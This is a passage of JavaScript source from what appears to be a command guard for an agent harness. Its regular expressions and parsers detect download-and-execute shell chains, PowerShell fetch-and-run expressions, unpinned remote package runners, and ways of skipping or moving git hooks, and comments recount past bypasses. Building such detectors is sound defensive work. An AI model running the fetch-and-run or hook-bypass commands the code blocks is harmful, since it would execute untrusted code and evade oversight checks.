				if (ch === BACKSLASH && i + 1 < s.length) { w += ch + s[i + 1]; i += 2; continue; }
				w += ch;
				i++;
				if (ch === '"') quote = '';
				continue;
			}
			if (ch === BACKSLASH && i + 1 < s.length) { w += ch + s[i + 1]; i += 2; continue; }
			if (ch === "'" || ch === '"') { quote = ch; w += ch; i++; continue; }
			if (ch === ' ' || ch === '\t' || ch === '>' || ch === '<' || ch === '(' || ch === ')' || ch === '{' || ch === '}') break;
			if ((ch === '1' || ch === '2' || ch === '&') && w === '' && s[i + 1] === '>') break;
			w += ch;
			i++;
		}
		return w;
	};
	while (i < s.length) {
		while (i < s.length && (s[i] === ' ' || s[i] === '\t' || s[i] === '(' || s[i] === ')' || s[i] === '{' || s[i] === '}')) i++;
		if (i >= s.length) break;
		const ch = s[i];
		if ((ch === '1' || ch === '2' || ch === '&') && s[i + 1] === '>') {
			const fd = ch;
			i += 2;
			if (s[i] === '>' || s[i] === '|') i++;
			if (s[i] === '&') { readWord(); continue; }
			const target = readWord();
			if (fd !== '2' && target) outRedirs.push(target);
			continue;
		}
		if (ch === '>') {
			i++;
			if (s[i] === '>' || s[i] === '|') i++;
			if (s[i] === '&') { readWord(); continue; }
			const target = readWord();
			if (target) outRedirs.push(target);
			continue;
		}
		if (ch === '<') {
			if (s[i + 1] === '<' || s[i + 1] === '(' || s[i + 1] === '&') {
				i += 2;
				continue;
			}
			i++;
			const target = readWord();
			if (target) inRedirs.push(target);
			continue;
		}
		const w = readWord();
		if (w) tokens.push(w);
		else i++;
	}
	return { tokens, outRedirs, inRedirs };
}

function unwrapStageCmd(tokens) {
	let idx = 0;
	while (idx < tokens.length) {
		const raw = stripOuterQuotes(tokens[idx]);
		if (/^[A-Za-z_][A-Za-z0-9_]*=/.test(raw)) { idx++; continue; }
		const name = raw === '.' ? '.' : base(programName(raw));
		if (!DL_WRAPPERS.has(name)) break;
		idx++;
		if (name === 'timeout') {
			while (idx < tokens.length && stripOuterQuotes(tokens[idx]).startsWith('-')) {
				const f = stripOuterQuotes(tokens[idx]);
				idx += (/^-(k|s)$/.test(f) ? 2 : 1);
			}
			if (idx < tokens.length) idx++; // duration positional
		} else if (name === 'env') {
			while (idx < tokens.length) {
				const t = stripOuterQuotes(tokens[idx]);
				if (/^[A-Za-z_][A-Za-z0-9_]*=/.test(t)) { idx++; continue; }
				if (t === '-u' || t === '-C') { idx += 2; continue; }
				if (t.startsWith('-')) { idx++; continue; }
				break;
			}
		} else if (name === 'sudo' || name === 'doas') {
			while (idx < tokens.length && stripOuterQuotes(tokens[idx]).startsWith('-')) {
				const f = stripOuterQuotes(tokens[idx]);
				idx += (/^-(u|g|C|p|r|t|h)$/.test(f) ? 2 : 1);
			}
		} else if (name === 'nice' || name === 'stdbuf') {
			while (idx < tokens.length && stripOuterQuotes(tokens[idx]).startsWith('-')) {
				const f = stripOuterQuotes(tokens[idx]);
				idx += (/^-(n|i|o|e)$/.test(f) ? 2 : 1);
			}
		} else {
			while (idx < tokens.length && stripOuterQuotes(tokens[idx]).startsWith('-')) idx++;
		}
	}
	const cmdRaw = idx < tokens.length ? stripOuterQuotes(tokens[idx]) : '';
	const cmdName = cmdRaw === '.' ? '.' : base(programName(cmdRaw));
	return { cmdRaw, cmdName, args: tokens.slice(idx + 1).map(stripOuterQuotes) };
}

function escapeRegExp(s) {
	return String(s).replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
}

function downloadAndExecChain(form) {
	if (!/\b(?:curl|wget|iwr|irm|invoke-webrequest|invoke-restmethod|fetch)\b/i.test(form)) return '';
	const stmts = splitCompoundStmts(form);
	if (stmts.length < 2) return '';
	const downloadedNorms = new Set();
	const downloadedBases = new Set();
	const chmoddedNorms = new Set();
	let downloadSeen = false;
	let unknownTarget = false;

	const addTarget = (raw) => {
		const n = normDownloadTarget(raw);
		if (!n) return;
		downloadedNorms.add(n);
		const b = path.posix.basename(n);
		if (b) downloadedBases.add(b);
	};

	const matchesTarget = (raw) => {
		const n = normDownloadTarget(raw);
		if (!n) return false;
		if (downloadedNorms.has(n)) return true;
		const b = path.posix.basename(n);
		return Boolean(b && downloadedBases.has(b));
	};

	const codeMentionsTarget = (code) => {
		const text = String(code || '');
		for (const target of downloadedNorms) {
			const re = new RegExp(`(?:^|[\\s"'\\x60;&|()])(?:\\.\\/)?${escapeRegExp(target)}(?=$|[\\s"'\\x60;&|()])`);
			if (re.test(text)) return true;
		}
		for (const b of downloadedBases) {
			const re = new RegExp(`(?:^|[\\s"'\\x60;&|()])(?:\\.\\/|\\/[A-Za-z0-9_./-]+\\/)${escapeRegExp(b)}(?=$|[\\s"'\\x60;&|()])`);
			if (re.test(text)) return true;
		}
		return false;
	};

	for (let sIdx = 0; sIdx < stmts.length; sIdx++) {
		const pipeStages = splitPipeStages(stmts[sIdx]).map(parseStageTokens);
		const unwrapped = pipeStages.map((st) => ({ st, ...unwrapStageCmd(st.tokens) }));

		// 1. Check if this statement executes a previously downloaded file.
		if (downloadSeen) {
			for (let pIdx = 0; pIdx < unwrapped.length; pIdx++) {
				const { st, cmdRaw, cmdName, args } = unwrapped[pIdx];
				if (!cmdRaw) continue;
				const isDirectPath = /^(?:\.[\\/]|\/|~\/|[A-Za-z]:[\\/])/.test(cmdRaw);
				const isInterp = DL_INTERPRETERS.has(cmdName);
				// Direct path execution (./X, /abs/X) or running a chmod +x downloaded path.
				if (isDirectPath && matchesTarget(cmdRaw)) {
					return 'a download-and-execute shell chain';
				}
				if (chmoddedNorms.has(normDownloadTarget(cmdRaw))) {
					return 'a download-and-execute shell chain';
				}
				if (unknownTarget && isDirectPath && !isInterp) {
					return 'a download-and-execute shell chain';
				}
				// Interpreter execution: sh/bash/zsh/dash/ash/source/./node/python/python3/perl/ruby/etc.
				if (isInterp) {
					if (st.inRedirs.some((r) => matchesTarget(r) || (unknownTarget && Boolean(normDownloadTarget(r))))) {
						return 'a download-and-execute shell chain';
					}
					for (let a = 0; a < args.length; a++) {
						const arg = args[a];
						if (!arg) continue;
						if (/^(?:-[ce]|-command)$/i.test(arg) && a + 1 < args.length) {
							if (codeMentionsTarget(args[a + 1])) return 'a download-and-execute shell chain';
							a++;
							continue;
						}
						if (arg === '--') continue;
						if (arg.startsWith('-')) {
							if (/^(?:-f|-file)$/i.test(arg) && a + 1 < args.length && matchesTarget(args[a + 1])) {
								return 'a download-and-execute shell chain';
							}
							continue;
						}
						if (matchesTarget(arg) || (unknownTarget && /^(?:\.[\\/]|\/|[A-Za-z0-9._-]+)$/.test(arg))) {
							return 'a download-and-execute shell chain';
						}
					}
				}
				// Piped-to-interpreter execution in a later statement (e.g., cat /tmp/a | sh).
				if (isInterp && pIdx > 0) {
					const prevStage = unwrapped[pIdx - 1];
					if (prevStage.args.some(matchesTarget) || prevStage.st.inRedirs.some(matchesTarget)) {
						return 'a download-and-execute shell chain';
					}
				}
				// Propagate renamed/copied/chmodded downloaded files.
				if (cmdName === 'mv' || cmdName === 'cp' || cmdName === 'install' || cmdName === 'ln') {
					const pos = args.filter((a) => a && !a.startsWith('-'));
					if (pos.length >= 2 && pos.slice(0, -1).some(matchesTarget)) {
						addTarget(pos[pos.length - 1]);
					}
				} else if (cmdName === 'chmod') {
					const pos = args.filter((a) => a && !/^--/.test(a));
					const modeIdx = pos.findIndex((a) => /^[ugoas]*\+[rwxXst]*x|^0?[0-7]*[1357][0-7]{0,2}$/.test(a));
					if (modeIdx >= 0) {
						for (const f of pos.slice(modeIdx + 1)) {
							if (matchesTarget(f)) {
								chmoddedNorms.add(normDownloadTarget(f));
							} else if (unknownTarget) {
								addTarget(f);
								chmoddedNorms.add(normDownloadTarget(f));
							}
						}
					}
				}
			}
		}

		// 2. Check if this statement downloads to a file (via -o, -O, --output, --output-document, >, >>, or | tee).
		const fetchIdx = unwrapped.findIndex((u) => DL_FETCHERS.has(u.cmdName));
		if (fetchIdx >= 0) {
			const { st, cmdName, args } = unwrapped[fetchIdx];
			let wroteHere = false;
			let implicitUrl = false;
			let wgetExplicitOut = false;
			for (const r of st.outRedirs) {
				const n = normDownloadTarget(r);
				if (n) { addTarget(r); wroteHere = true; }
			}
			for (let a = 0; a < args.length; a++) {
				const arg = args[a];
				const lo = arg.toLowerCase();
				if (cmdName === 'curl') {
					if (arg === '-o' || lo === '--output') {
						if (a + 1 < args.length) { addTarget(args[++a]); wroteHere = true; }
					} else if (lo.startsWith('--output=')) {
						addTarget(arg.slice('--output='.length));
						wroteHere = true;
					} else if (/^-[A-Za-z0-9]*o/.test(arg) && !arg.startsWith('--')) {
						const tail = arg.slice(arg.indexOf('o') + 1);
						if (tail) { addTarget(tail); wroteHere = true; }
						else if (a + 1 < args.length) { addTarget(args[++a]); wroteHere = true; }
					} else if (arg === '-O' || lo === '--remote-name' || (/^-[A-Za-z0-9]*O/.test(arg) && !arg.startsWith('--'))) {
						implicitUrl = true;
					}
				} else if (cmdName === 'wget') {
					if (arg === '-O' || lo === '--output-document') {
						wgetExplicitOut = true;
						if (a + 1 < args.length) {
							const out = args[++a];
							if (out !== '-') { addTarget(out); wroteHere = true; }
						}
					} else if (lo.startsWith('--output-document=')) {
						wgetExplicitOut = true;
						const out = arg.slice('--output-document='.length);
						if (out !== '-') { addTarget(out); wroteHere = true; }
					} else if (/^-[A-Za-z0-9]*O/.test(arg) && !arg.startsWith('--')) {
						wgetExplicitOut = true;
						const tail = arg.slice(arg.indexOf('O') + 1);
						const out = tail || (a + 1 < args.length ? args[++a] : '');
						if (out && out !== '-') { addTarget(out); wroteHere = true; }
					}
				} else {
					if (lo === '-outfile' || lo === '-o') {
						if (a + 1 < args.length) { addTarget(args[++a]); wroteHere = true; }
					} else if (lo.startsWith('-outfile:')) {
						addTarget(arg.slice('-outfile:'.length));
						wroteHere = true;
					}
				}
			}
			// Check downstream pipe stages (e.g., | tee [-a] file, or | filter > file).
			for (let p = fetchIdx + 1; p < unwrapped.length; p++) {
				const down = unwrapped[p];
				if (down.cmdName === 'tee') {
					let afterDash = false;
					for (const ta of down.args) {
						if (!afterDash && ta === '--') { afterDash = true; continue; }
						if (!afterDash && ta.startsWith('-')) continue;
						const n = normDownloadTarget(ta);
						if (n) { addTarget(ta); wroteHere = true; }
					}
				}
				for (const r of down.st.outRedirs) {
					const n = normDownloadTarget(r);
					if (n) { addTarget(r); wroteHere = true; }
				}
			}
			if (cmdName === 'wget' && !wgetExplicitOut && !wroteHere && unwrapped.length === 1) {
				implicitUrl = true;
			}
			if (implicitUrl) {
				let foundBase = false;
				for (const arg of args) {
					if (/^https?:\/\//i.test(arg)) {
						const b = urlBasename(arg);
						if (b) { addTarget(b); foundBase = true; wroteHere = true; }
					}
				}
				if (!foundBase) { unknownTarget = true; wroteHere = true; }
			}
			if (wroteHere) downloadSeen = true;
		}
	}
	return '';
}

const PS_IEX_FETCH_RE = /\b(?:iex|invoke-expression)\b(?:\s{1,16}-c(?:ommand)?)?\s{0,16}["']?\$?\(\s{0,16}(?:\(\s{0,8})?(?:(?:irm|iwr|invoke-restmethod|invoke-webrequest|curl|wget)\b[^\n)]{0,240}|(?:new-object\s{1,16}(?:system\.)?net\.webclient|\[(?:system\.)?net\.webclient\]::new\(\))[^\n;]{0,120}\.(?:downloadstring|downloaddata|openread)\s{0,8}\([^\n)]{0,240})/i;
const PS_SCRIPTBLOCK_FETCH_RE = /(?:^|[\s;|&("'])[&.]\s{0,16}\(?\s{0,16}\[(?:system\.management\.automation\.)?scriptblock\]::create\s{0,8}\(\s{0,16}\(?\s{0,16}(?:(?:irm|iwr|invoke-restmethod|invoke-webrequest|curl|wget)\b[^\n)]{0,240}|(?:new-object\s{1,16}(?:system\.)?net\.webclient|\[(?:system\.)?net\.webclient\]::new\(\))[^\n;]{0,120}\.(?:downloadstring|downloaddata|openread)\s{0,8}\([^\n)]{0,240})/i;

function isLocalOrRfc1918Url(rawUrl) {
	const cleaned = stripOuterQuotes(rawUrl).trim();
	if (!/^https?:\/\//i.test(cleaned)) return false;
	const stripped = cleaned.replace(/^https?:\/\//i, '');
	const beforeQ = stripped.split(/[/?#]/)[0].replace(/^[^@]*@/, '');
	const host = (beforeQ.startsWith('[')
		? beforeQ.slice(1, beforeQ.indexOf(']') > 0 ? beforeQ.indexOf(']') : beforeQ.length)
		: beforeQ.split(':')[0]
	).toLowerCase().replace(/\.+$/, '');
	if (!host) return false;
	if (host === 'localhost' || host === '::1' || host === '0:0:0:0:0:0:0:1' || host === '0.0.0.0') return true;
	const v4 = parseIPv4(host);
	if (v4 !== null) return isLocalOrRfc1918IPv4(v4);
	if (host.includes(':')) return /^(?:fe80:|f[cd][0-9a-f]{2}:)/i.test(host);
	return false;
}

function isLocalOnlyFetchSnippet(snippet) {
	const urls = String(snippet || '').match(/https?:\/\/[^\s"'`)}\]]{1,240}/gi);
	if (!urls || !urls.length) return false;
	return urls.every(isLocalOrRfc1918Url);
}

function inboundFetchAndRun(text) {
	const slice = String(text || '').slice(0, 8192);
	const forms = [slice, slice.replace(/""|''/g, '').replace(/\\([A-Za-z])/g, '$1')];
	for (const form of forms) {
		if (/(?:^|[\s;|&(])(?:bash|sh|zsh|dash|ash|ksh|source|\.)\s{1,16}<\(\s{0,16}(?:curl|wget|fetch|\$[a-z_][a-z0-9_]{0,32})\b/i.test(form)) {
			return 'a shell running a remote fetch via process substitution';
		}
		if (/\b(?:sh|bash|zsh|dash|ash|ksh|python3?|node)\s{1,16}(?:-[ce]|-Command)\s{1,16}["']?\s{0,8}(?:\$\(|`)\s{0,16}(?:curl|wget|iwr|irm|fetch)\b/i.test(form)) {
			return 'a shell running a remote fetch';
		}
		const psIexMatch = PS_IEX_FETCH_RE.exec(form);
		if (psIexMatch && !isLocalOnlyFetchSnippet(psIexMatch[0])) {
			return 'a PowerShell fetch-and-run expression';
		}
		const psSbMatch = PS_SCRIPTBLOCK_FETCH_RE.exec(form);
		if (psSbMatch && !isLocalOnlyFetchSnippet(psSbMatch[0])) {
			return 'a PowerShell scriptblock fetch-and-run expression';
		}
		if (/\b(?:curl|wget|iwr|irm|invoke-webrequest|invoke-restmethod)\b[^\n|]{0,220}\|\s{0,16}(?:(?:sudo|env|doas)\s{1,16}){0,2}(?:\/[a-z0-9_./-]{1,48}\/)?(?:sh|bash|zsh|dash|ash|ksh|pwsh|powershell|iex|invoke-expression|python3?|node|perl|ruby|base64)\b/i.test(form)) {
			return 'an inbound fetch-and-run pipe to a shell';
		}
		if (/\$\(\s{0,8}(?:echo|printf)\s{1,8}["']?(?:curl|wget)["']?\s{0,8}\)[^\n|]{0,200}\|\s{0,16}(?:sh|bash|zsh|dash|ash|ksh)\b/i.test(form)) {
			return 'a disguised fetch-and-run pipe to a shell';
		}
		const dlExec = downloadAndExecChain(form);
		if (dlExec) return dlExec;
		if (/\b(?:npx|pnpx|pnpm\s{1,8}dlx|bunx|uvx|pipx\s{1,8}run)\b[^\n;&|]{0,180}(?:https?:\/\/|git\+|github:|\.tgz\b|\.tar\.gz\b|\bskills\s{1,8}add\b|\bclawhub\b)/i.test(form)) {
			return 'a package runner executing an unpinned remote source';
		}
	}
	return '';
}

function netEscape(args, isCurl = false, braceEnd = false) {
	if (args.some((w) => w === '--unix-socket' || w.startsWith('--unix-socket=') || w === '--abstract-unix-socket' || w.startsWith('--abstract-unix-socket='))) return 'an HTTP request over a unix socket';
	if (isCurl) {
		if (braceEnd) return 'an HTTP request with a URL glob';
		for (let i = 0; i < args.length; i++) {
			const w = args[i];
			if (CURL_NON_URL_FLAGS.has(w)) { i++; continue; }
			if (w.startsWith('--url=')) { if (hasCurlGlob(w.slice('--url='.length))) return 'an HTTP request with a URL glob'; continue; }
			if (w === '--url') { if (i + 1 < args.length && hasCurlGlob(args[++i])) return 'an HTTP request with a URL glob'; continue; }
			if (w.startsWith('-')) continue;
			if (hasCurlGlob(w)) return 'an HTTP request with a URL glob';
		}
	}
	for (const w of args) {
		const hit = unsafeHostReason(w) || egressHostReason(w);
		if (hit) return hit;
	}
	return '';
}

// K515 + U0/U1: ls-remote stays a read for one remote name or one public https address, and allows read-only
// --tags ref globs (e.g. git ls-remote --tags origin "v2.*") after a validated remote. Any -u, --upload-pack, or
// --exec spelling runs a pack program. An address with userinfo, the metadata host, or a carrier-grade host is not a public remote.
function lsRemoteHold(args) {
	const unsafeHost = (w) => /@/.test(w) || Boolean(unsafeHostReason(w));
	let remote = false;
	let hasTags = false;
	let afterDash = false;
	for (let i = 0; i < args.length; i++) {
		const w = args[i];
		if (!afterDash && w === '--') { afterDash = true; continue; }
		if (!afterDash) {
			const opt = w.split('=')[0];
			if ((opt.startsWith('--u') && '--upload-pack'.startsWith(opt)) || (opt.startsWith('--e') && '--exec'.startsWith(opt))) return 'git ls-remote that runs a pack program';
			if (opt === '--tags') { hasTags = true; continue; }
			if (!w.startsWith('--') && w.startsWith('-')) {
				let takesNext = false;
				for (let k = 1; k < w.length; k++) {
					const ch = w[k];
					if (ch === 'u') return 'git ls-remote that runs a pack program';
					if (ch === 't') hasTags = true;
					if (ch === 'o') { takesNext = k === w.length - 1; break; }
					if (!/[a-z]/.test(ch)) break;
				}
				if (takesNext) i++;
				continue;
			}
			if (w.startsWith('--')) {
				if (!w.includes('=') && (w === '--sort' || w === '--server-option' || (w.startsWith('--so') && '--sort'.startsWith(w)) || (w.startsWith('--se') && '--server-option'.startsWith(w)))) i++;
				continue;
			}
		}
		if (/[*?\[]/.test(w)) {
			if (remote && hasTags && !w.includes(':') && !w.includes('@') && !w.includes('..') && /^[a-z0-9._/*?[\]-]+$/.test(w)) continue;
			return 'git ls-remote with a glob';
		}
		if (unsafeHost(w)) return 'git ls-remote with a remote the guard cannot read';
		if (!remote) {
			const okHttps = w.startsWith('https://') && /^https:\/\/[^\s@*:]+$/.test(w);
			const okName = /^[a-z0-9_.][\w.-]*$/.test(w);
			if (!okHttps && !okName) return 'git ls-remote with a remote the guard cannot read';
			remote = true;
			continue;
		}
		if (w.includes(':')) return 'git ls-remote with a remote the guard cannot read';
	}
	return '';
}

// Wrappers and shell keywords run the next program. Fail closed: only known non-executing readers, printers, lookups
// and plain file/VCS commands exempt a later word from being read as an executed program.
const SHELL_LEADERS = new Set(['if', 'elif', 'while', 'until', 'then', 'do', 'else', 'coproc', '!']);
const NON_EXEC = new Set([
	'echo', 'printf', 'write-host', 'write-output',
	'grep', 'egrep', 'fgrep', 'rg', 'findstr', 'select-string', 'sls',
	'man', 'which', 'whereis', 'where', 'whatis', 'apropos', 'help', 'info', 'type', 'get-help', 'get-command', 'gcm',
	'git', 'gh',
	'cat', 'head', 'tail', 'wc', 'ls', 'dir', 'stat', 'file', 'test', '[', '[[', 'true', 'false',
	'get-content', 'gc', 'get-childitem', 'gci', 'get-item', 'gi',
	'pwd', 'cd', 'chdir', 'pushd', 'popd', 'set-location', 'sl',
	'diff', 'cmp', 'sort', 'uniq', 'cut', 'tr', 'basename', 'dirname', 'realpath', 'readlink',
	'mkdir', 'md', 'touch', 'cp', 'copy', 'mv', 'move', 'rm', 'rmdir', 'del', 'chmod', 'chown',
	'pip', 'pip3', 'brew', 'apt', 'apt-get', 'cargo', 'gem',
]);
const CONTAINER_READ_SUBS = new Set(['ps', 'images', 'pull', 'inspect', 'logs', 'rm', 'rmi', 'tag', 'build', 'buildx', 'history', 'version', 'info', 'stats', 'top', 'port', 'diff', 'search', 'network', 'volume', 'system']);
const CWD_CHANGERS = new Set(['cd', 'pushd', 'chdir', 'set-location', 'sl', 'push-location']);
// git rebase options whose value is the next word: a -- there is that value (-X --, --strategy-option --), not the end of
// the options, so an --exec or -x after it still runs. A long option counts by any start git accepts (--strategy-opt).
// Read wrongly as one, a word only keeps the scan going, so the list fails closed.
const REBASE_VALUE_LONG = ['--strategy-option', '--strategy', '--onto', '--trailer', '--whitespace', '--empty'];
function rebaseTakesValue(rw) {
	const w = String(rw || '');
	if (/^-[A-Za-z]*[XsC]$/.test(w)) return true;
	return w.length > 2 && w.startsWith('--') && !w.includes('=') && REBASE_VALUE_LONG.some((o) => o.startsWith(w.toLowerCase()));
}
// The commands a git rebase runs by --exec or -x (attached, after =, or as the next word), read past -- when -- is the
// value of the option before it.
function rebasePayloads(words, rawWords, subAt) {
	const out = [];
	for (let k = subAt + 1; k < rawWords.length; k++) {
		if (words[k] === '--' && !rebaseTakesValue(rawWords[k - 1])) break;
		if (/^--exec?=/.test(words[k])) out.push(rawWords[k].slice(rawWords[k].indexOf('=') + 1));
		else if (words[k] === '--exec' || words[k] === '--exe' || rawWords[k] === '-x' || /^-[a-rt-wyz]*x$/.test(rawWords[k])) {
			if (k + 1 < rawWords.length) { out.push(rawWords[k + 1]); k++; }
		} else {
			const mx = /^-[a-rt-wyz]*x([\s\S]+)$/.exec(rawWords[k]);
			if (mx) out.push(mx[1]);
		}
	}
	return out.filter(Boolean);
}
function commandHere(words, i, raw = words) {
	if (i === 0) return true;
	let j = 0;
	while (j < i && (/^[a-z_][a-z0-9_]*=/.test(words[j]) || SHELL_LEADERS.has(words[j]))) j++;
	if (j >= i) return true;
	const head = base(programName(words[j]));
	if (head === 'command' && /^-[pvV]*[vV][pvV]*$/.test(words[j + 1] ?? '')) return false;
	if (head === 'find') return words.slice(j + 1, i).some((w) => /^-(exec|execdir|ok|okdir)$/.test(w));
	if (head === 'for' && words[j + 2] === 'in') return false;
	if ((head === 'docker' || head === 'podman') && CONTAINER_READ_SUBS.has(words[j + 1] ?? '')) return false;
	if ((head === 'npm' || head === 'pnpm' || head === 'yarn') && words[j + 1] !== 'exec' && words[j + 1] !== 'x') return false;
	if (TEXT_SEARCHERS.has(head) && words.slice(j + 1, i).some((w) => /^--(pre|hostname-bin)(=|$)/.test(w))) return true;
	if (head === 'git') {
		const subAt = gitSubAt(words, j + 1);
		const sub = words[subAt];
		if (sub === 'bisect') {
			let k = subAt + 1;
			while (k < i && words[k].startsWith('-')) k++;
			if (words[k] === 'run' && i > k) return commandHere(words.slice(k + 1), i - (k + 1), raw.slice(k + 1));
		}
		if (sub === 'submodule') {
			let k = subAt + 1;
			while (k < i && words[k].startsWith('-')) k++;
			if (words[k] === 'foreach') {
				let m = k + 1;
				while (m < i && words[m].startsWith('-')) {
					if (words[m] === '--') { m++; break; }
					m++;
				}
				if (i >= m) return commandHere(words.slice(m), i - m, raw.slice(m));
			}
		}
		if (sub === 'rebase') {
			for (let k = subAt + 1; k < i; k++) {
				if (words[k] === '--' && !rebaseTakesValue(raw[k - 1] ?? words[k - 1])) break;
				const rw = raw[k] ?? words[k];
				if (words[k] === '--exec' || words[k] === '--exe' || rw === '-x' || /^-[a-rt-wyz]*x$/.test(rw)) {
					if (i === k + 1) return true;
					k++;
				}
			}
		}
	}
	return !NON_EXEC.has(head);
}

// The program a word names, whatever folder it sits in: "C:/Program Files/Git/cmd/git.exe" -> "git.exe".
function programName(word) {
	const parts = word.split('/').join(BACKSLASH).split(BACKSLASH);
	return parts[parts.length - 1].toLowerCase();
}

// Where git's subcommand sits: past its options, and past the value an option takes (-C ., -c x=y).
function gitSubAt(words, start) {
	let i = start;
	while (i < words.length && words[i].startsWith('-')) i += GIT_VALUE_OPTIONS.has(words[i]) ? 2 : 1;
	return i;
}

// The git commands that run a project hook (pre-commit, commit-msg, pre-push and the others the shims run).
const HOOK_SUBS = new Set(['commit', 'push', 'merge', 'rebase', 'am', 'pull', 'cherry-pick', 'revert', 'checkout', 'switch']);

// K515: whether the words after `git config` are a plain read. Fails closed: any write, unset or edit flag, any flag not
// listed (an abbreviation such as --unse included), a value flag with no value, or a second positional (a value to set)
// is no read. A read mode takes its key (--get, --get-all, --get-regexp, get) or none (--list, -l, list); no mode with
// exactly one key is a read too. --show-origin and --show-scope only change what a read prints.
function configReadOnly(args, lenient = false) {
	const WRITES = new Set(['-e', '--edit', 'edit', '--unset', '--unset-all', 'unset', '--add', '--replace-all', '--rename-section', '--remove-section', 'set', 'rename-section', 'remove-section']);
	const GET_MODES = new Set(['--get', '--get-all', '--get-regexp', 'get']);
	const LIST_MODES = new Set(['--list', '-l', 'list']);
	const MODIFIERS = new Set(['--global', '--system', '--local', '--worktree', '--includes', '--no-includes', '--null', '-z', '--name-only', '--show-origin', '--show-scope']);
	const VALUE_FLAGS = new Set(['-f', '--file', '--blob', '-t', '--type', '--default']);
	// Type flags only change how a read prints; they pass when no hooks setting is named.
	const TYPES = new Set(['--bool', '--int', '--bool-or-int', '--path', '--expiry-date', '--no-type', '--fixed-value']);
	let mode = '';
	let positionals = 0;
	for (let i = 0; i < args.length; i++) {
		const w = args[i];
		if (w === '--') { positionals += args.length - i - 1; break; }
		if (WRITES.has(w)) return false;
		if (GET_MODES.has(w) || LIST_MODES.has(w)) {
			// get and list are subcommands only as the first word; later they are a key or a value.
			if ((w === 'get' || w === 'list') && positionals + (mode ? 1 : 0) > 0) { positionals++; continue; }
			if (mode) return false;
			mode = LIST_MODES.has(w) ? 'list' : 'get';
			continue;
		}
		if (MODIFIERS.has(w) || (lenient && TYPES.has(w))) continue;
		if (VALUE_FLAGS.has(w)) { if (i + 1 >= args.length) return false; i++; continue; }
		if (/^--(file|blob|type|default)=/.test(w)) continue;
		if (w.startsWith('-') && w !== '-') return false;
		positionals++;
	}
	return mode === 'list' ? positionals === 0 : mode === 'get' ? (positionals === 1 || positionals === 2) : positionals === 1;
}

// Check unsplit command text (raw and plainText) for hookspath or includeIf. before comma-splitting.
function rawHookMatch(s) {
	const low = String(s || '').replace(/[\\`^'"]/g, '').toLowerCase();
	return low.includes('hookspath') || /(?:^|[\s=])include(?:if\.|\.path(?:=|$|\s))/.test(low);
}
function rawKitRoleMatch(s) {
	const low = String(s || '').replace(/[\\`^'"]/g, '').toLowerCase();
	return /(?:^|[\s=,-]|-c)kit\.role(?:[=\s]|$)/.test(low);
}
function rawFormsOf(raw, tool) {
	if (!raw) return [];
	const forms = [raw];
	try { const p = plainText(raw, tool); if (p !== raw) forms.push(p); } catch { /* keep raw */ }
	return forms;
}

// The git hooks are the last check before a commit or a push leaves: skipping them, or moving where git finds them,
// holds the command (T1: on 1.24.0 both ran with no guard, and a push then landed on main). Reading the setting passes.
function gitHooksOff(words, start, at, raw = '', tool = '') {
	// git takes a long option by any start that names only it: --no-verif skips the hooks too (the 1.25.0 sweep).
	// K509: a bare --no- (or --no-v, --no-ve, --no-ver...) is an ambiguous start of --no-verify and of --no-edit, --no-verbose
	// and the others; a complete flag such as --no-edit is not matched, so it passes.
	if (words.slice(start).some((w) => /^--no-(?:v(?:e(?:r(?:i(?:f(?:y)?)?)?)?)?)?(=|$)/.test(w))) return 'git with its hooks skipped';
	// commit's -n is --no-verify, alone or in a cluster of short flags (-anm x); a flag that takes a value ends the
	// cluster, so -mn is a message "n".
	if (words[at] === 'commit') {
		for (const w of words.slice(at + 1)) {
			if (w === '--') break;
			if (!/^-[a-z]/.test(w)) continue;
			for (const ch of w.slice(1)) {
				if (ch === 'n') return 'git with its hooks skipped';
				if ('mfcct'.includes(ch) || /[^a-z]/.test(ch)) break;
			}
		}
	}
	// An included config file can set the hooks path out of sight (-c include.path=f, includeIf.<cond>.path; the 1.26.0
	// security review, S2). Check unsplit raw/plainText before comma-splitting as well as tokenized words.
	// K515: an inline override before the subcommand (-c core.hooksPath=x config --get y) is always held; a read after
	// config passes only when every word is a known read flag and one key remains (configReadOnly).
	const mentionsHooks = (w) => w.includes('hookspath') || /(^|=)include(if\..*|\.path(=|$))/.test(w);
	const rForms = rawFormsOf(raw, tool);
	const subWord = words[at];
	let rawPreMentioned = false;
	let rawPostMentioned = false;
	if (rForms.length) {
		if (subWord === 'config' || subWord === 'grep') {
			const subRe = new RegExp(`\\b${subWord}\\b`, 'i');
			for (const rf of rForms) {
				const idx = rf.search(subRe);
				if (idx < 0) { if (rawHookMatch(rf)) rawPreMentioned = true; }
				else {
					if (rawHookMatch(rf.slice(0, idx))) rawPreMentioned = true;
					if (rawHookMatch(rf.slice(idx + subWord.length))) rawPostMentioned = true;
				}
			}
		} else if (rForms.some(rawHookMatch)) {
			rawPreMentioned = true;
		}
	}
	if (rawPreMentioned || words.slice(0, at).some(mentionsHooks)) return 'git with its hooks moved';
	const args = words.slice(at + 1);
	const mentioned = rawPostMentioned || args.some(mentionsHooks);
	// git grep names hooksPath as a pattern, not a move. A pipe or a redirect of that search is held at the call.
	if (words[at] !== 'config' && words[at] !== 'grep') { if (mentioned) return 'git with its hooks moved'; }
	// A config call that names a read flag is read strictly too: git config --get --remove-section a is no read.
	else if ((mentioned || args.some((w) => /^(--get|--get-all|--get-regexp|--list|-l)$/.test(w)) || args[0] === 'get' || args[0] === 'list') && !configReadOnly(args, !mentioned)) return mentioned ? 'git with its hooks moved' : 'git config that is not a plain read';
	// Another git folder brings its own config, aliases, hooks and the programs its config names (a pager, fsmonitor):
	// any git command that names one is held, reads too (S2, and the reviews on a192e1f and 46260d3).
	if (words.slice(0, at).some((w) => /^(--git-dir(=|$)|git_dir=|git_common_dir=)/.test(w))) return 'git with its hooks moved';
	// git config --edit opens the whole file, hooksPath included, and remove-section or rename-section drops or moves the
	// core section that holds it. git takes a unique prefix of a long option (--ed, --rem, --ren), and -e rides in a cluster
	// of short flags (-le) up to a flag that takes a value (-f, -t), so those spellings are held too (K515 U4-R2).
	if (words[at] === 'config') {
		for (const w of args) {
			if (w === '--') break;
			if (w === '-e' || w === 'edit' || w === 'remove-section' || w === 'rename-section') return 'git with its hooks moved';
			if (/^-[a-z]*e/.test(w) && w.slice(1).split(/[ft]/)[0].includes('e')) return 'git with its hooks moved';
			if (w.startsWith('--')) {
				const base = w.split('=')[0];
				if ((base.length >= 4 && '--edit'.startsWith(base)) || (base.length >= 5 && ('--remove-section'.startsWith(base) || '--rename-section'.startsWith(base)))) return 'git with its hooks moved';
			}
		}
	}
